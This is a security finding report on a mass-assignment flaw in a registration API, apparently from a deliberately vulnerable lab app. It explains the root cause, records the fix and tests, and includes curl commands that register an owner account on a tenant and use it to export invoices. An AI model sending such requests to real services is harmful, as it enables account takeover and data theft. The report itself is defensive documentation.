# V-11 — Mass Assignment (Privilege Escalation)

| Field | Value |
|---|---|
| **Severity** | High |
| **CVSS 3.1** | 9.1 Critical (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`) |
| **Rating note** | Rated High, one band below the score, because the attacker must already know the target tenant's UUID, which the app does not publish. |
| **CWE** | CWE-915 — Mass Assignment |
| **Endpoint** | `POST /api/v1/auth/register` |
| **Component** | `target-app/src/auth/routes.js` |
| **Status** | Fixed on `main`. See [Status](#status). |

## Status

**Branch `main`:** fixed and retested. Registration needs an invitation from a tenant owner. The invitation fixes the tenant, email and role on the server, expires after 72 hours and works once. The token goes only to the invited address. A request that sends `tenant_id` or `role` is refused.

- **Code:** [`target-app/src/auth/routes.js`](../../../lendstack/target-app/src/auth/routes.js), [`target-app/src/invitations/routes.js`](../../../lendstack/target-app/src/invitations/routes.js), [`infra/migrations/006-fix-v11-invitations.sql`](../../../lendstack/infra/migrations/006-fix-v11-invitations.sql)
- **Tests** in [`target-app/test/webapp.test.js`](../../../lendstack/target-app/test/webapp.test.js): "V-11: registration without an invitation is refused"; "V-11: an invitation fixes tenant, email and role, and works once"; "V-11: one invitation used many times at once creates one user"; "V-11: an expired or replaced invitation is refused"; "V-11: only an owner can invite, and only with a known role"

**Branch `vulnerable`:** still open. That branch keeps the code this finding describes.

The rest of this page describes the original code.

## Summary
The registration endpoint extracts the `role` and `tenant_id` parameters directly from the request body and inserts them into the database without authorization checks. An unauthenticated attacker can register a new account with `role: "owner"` on any tenant, granting them full administrative access to that tenant's data.

## Evidence
1. Register as owner of Acme:
   curl -s -X POST localhost:3000/api/v1/auth/register -H 'content-type: application/json' -d '{"tenant_id":"a0000001-0000-4000-8000-000000000001","email":"v11@evil.test","password":"Test123!","role":"owner"}' | jq .
   Response: 201 Created with "role": "owner".

2. Prove escalation via owner-only endpoint:
   TOKEN=$(curl -s -X POST localhost:3000/api/v1/auth/login -H 'content-type: application/json' -d '{"email":"v11@evil.test","password":"Test123!"}' | jq -r .access_token)
   curl -s -H "Authorization: Bearer $TOKEN" localhost:3000/api/v1/admin/export | jq '.invoices | length'
   Response: 5 (Acme's invoices). The control test returns 403 for an analyst, proving the endpoint is genuinely role-gated.

## Root Cause
The auth/routes.js file extracts parameters using destructuring:
const { tenant_id, email, password, role = 'analyst' } = req.body || {};
It then inserts them directly via SQL. The application trusts the client to provide its own authorization level and tenant assignment.

## Fix
Never accept role or tenant_id from the client during self-registration. Default to analyst. User creation for other roles or tenants must require an existing admin's authorization (e.g., an invitation token).
